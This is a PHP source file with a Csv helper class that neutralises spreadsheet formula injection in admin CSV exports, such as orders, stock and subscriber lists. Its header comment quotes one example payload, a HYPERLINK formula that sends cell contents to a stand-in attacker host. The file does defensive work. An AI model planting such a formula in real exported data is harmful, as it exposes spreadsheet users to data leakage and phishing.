<?php
/**
 * CSV export cell/line primitives.
 *
 * Spreadsheet applications evaluate a cell that starts with `=`, `+`, `-`, `@`,
 * TAB or CR as a formula, even when the file is a plain `.csv` attachment — so a
 * product name, customer note or newsletter source like
 *
 *     =HYPERLINK("http://attacker/"&A1,"click")
 *
 * turns an operator's export into a credential/phishing attack ("CSV formula
 * injection", OWASP). The value is escaped by prefixing an apostrophe, which the
 * spreadsheet reads as "literal text" instead of a formula.
 *
 * Everything that writes a downloadable CSV with user-controlled values goes
 * through this class: sale orders, returns, abandoned carts, warehouse stock,
 * supplier orders and the newsletter subscriber export.
 *
 * @package    DockerCart
 * @subpackage Admin
 */

declare(strict_types=1);

namespace Dockercart\Admin;

final class Csv {
	/**
	 * Cell value with formula injection neutralised.
	 *
	 * Only strings are prefixed: a real integer/float (`-1`) is data, not a
	 * formula, and a numeric string is prefixed because once it reaches the
	 * spreadsheet it is indistinguishable from a typed formula.
	 */
	public static function cell($value): string {
		$text = $value === null ? '' : (string)$value;

		if (is_string($value) && $text !== '') {
			$first = $text[0];

			if ($first === '=' || $first === '+' || $first === '-' || $first === '@' || $first === "\t" || $first === "\r") {
				return "'" . $text;
			}
		}

		return $text;
	}

	/**
	 * One fully quoted CSV line (RFC 4180, CRLF) — the format the exports used
	 * before, with the cell hardening applied.
	 *
	 * @param array<int, mixed> $fields
	 */
	public static function line(array $fields): string {
		$quoted = array();

		foreach ($fields as $field) {
			$quoted[] = '"' . str_replace('"', '""', self::cell($field)) . '"';
		}

		return implode(',', $quoted) . "\r\n";
	}

	/**
	 * fputcsv() with the same hardening, for streaming exports
	 * (`php://output`) that should not build the whole file in memory.
	 *
	 * @param resource          $handle
	 * @param array<int, mixed> $fields
	 */
	public static function write($handle, array $fields): void {
		$cells = array();

		foreach ($fields as $field) {
			$cells[] = self::cell($field);
		}

		fputcsv($handle, $cells);
	}
}
